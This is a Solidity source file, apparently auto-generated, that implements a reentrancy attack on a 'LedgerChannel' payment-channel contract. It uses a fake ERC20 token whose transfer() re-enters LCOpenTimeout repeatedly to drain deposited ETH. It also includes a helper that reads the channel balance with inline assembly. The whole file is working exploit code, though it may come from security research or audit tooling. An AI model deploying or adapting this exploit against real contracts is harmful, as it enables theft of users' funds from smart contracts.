// SPDX-License-Identifier: MIT
// Auto-generated Attacker for LedgerChannel
// Pattern: payment_channel
pragma solidity ^0.8.20;

interface ILedgerChannel {
    function createChannel(
        bytes32 _lcID,
        address payable _partyI,
        uint256 _confirmTime,
        address _token,
        uint256[2] memory _balances
    ) external payable;
    function LCOpenTimeout(bytes32 _lcID) external;
}

/// @notice ERC20 を偽装する悪意あるトークン — transfer() でリエントランシーを発動
contract LedgerChannel_MaliciousToken {
    ILedgerChannel target;
    LedgerChannel_Attacker attackContract;
    bytes32 channelId;

    constructor(address _target, address payable _attackContract) {
        target = ILedgerChannel(_target);
        attackContract = LedgerChannel_Attacker(_attackContract);
    }

    function setChannelId(bytes32 _id) external {
        channelId = _id;
    }

    /// @notice createChannel 内の transferFrom を通過させる
    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    /// @notice LCOpenTimeout 内の token.transfer() で呼ばれる — リエントランシーのトリガー
    function transfer(address, uint256) external returns (bool) {
        attackContract.triggerReentrancy();
        return true;
    }

    /// @notice balanceOf (一部のコントラクトが呼ぶ可能性あり)
    function balanceOf(address) external pure returns (uint256) {
        return 0;
    }
}

contract LedgerChannel_Attacker {
    ILedgerChannel public target;
    LedgerChannel_MaliciousToken public token;
    bytes32 public channelId;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = ILedgerChannel(_target);
        maxAttacks = _maxAttacks;
        token = new LedgerChannel_MaliciousToken(_target, payable(address(this)));
    }

    /// @notice Step 1: チャンネルを作成して自身の ETH + ダミートークンをデポジット
    function prepare() external {
        attackCount = 0;
        channelId = keccak256(abi.encodePacked(address(this), block.timestamp));
        token.setChannelId(channelId);
        uint256 amount = address(this).balance;
        uint256[2] memory balances = [amount, uint256(100)];
        target.createChannel{value: amount}(
            channelId,
            payable(address(this)),          // partyI = self
            0,                               // confirmTime = 0
            address(token),                  // MaliciousToken
            balances
        );
    }

    /// @notice Step 2: タイムアウト後に攻撃実行
    function execute() external {
        attackCount = 0;
        target.LCOpenTimeout(channelId);
    }

    /// @notice MaliciousToken.transfer() から呼ばれるリエントランシーループ
    function triggerReentrancy() external {
        if (attackCount < maxAttacks) {
            attackCount++;
            target.LCOpenTimeout(channelId);
        }
    }

    /// @notice ETH 受信用
    receive() external payable {}

    /// @notice チャンネル内のpartyA ETH残高を読み取る（チャンネルの生死確認）
    /// @dev getChannel(bytes32) ABI layout:
    ///      address[2](64B) + uint256[4] ethBalances(128B) + ...
    ///      → ethBalances[0] は ABI offset 64 = mload(data+96)
    function channelEthBalance() external view returns (uint256) {
        (bool ok, bytes memory data) = address(target).staticcall(
            abi.encodeWithSignature("getChannel(bytes32)", channelId)
        );
        // getChannel returns fixed-size arrays (static types) — all inline, no offset pointers
        // [0-63]:  address[2] partyAddresses
        // [64-95]: ethBalances[0]  ← target
        if (!ok || data.length < 96) return 0;
        uint256 bal;
        assembly {
            bal := mload(add(data, 96)) // 32 (length prefix) + 64 (partyAddresses)
        }
        return bal;
    }
}
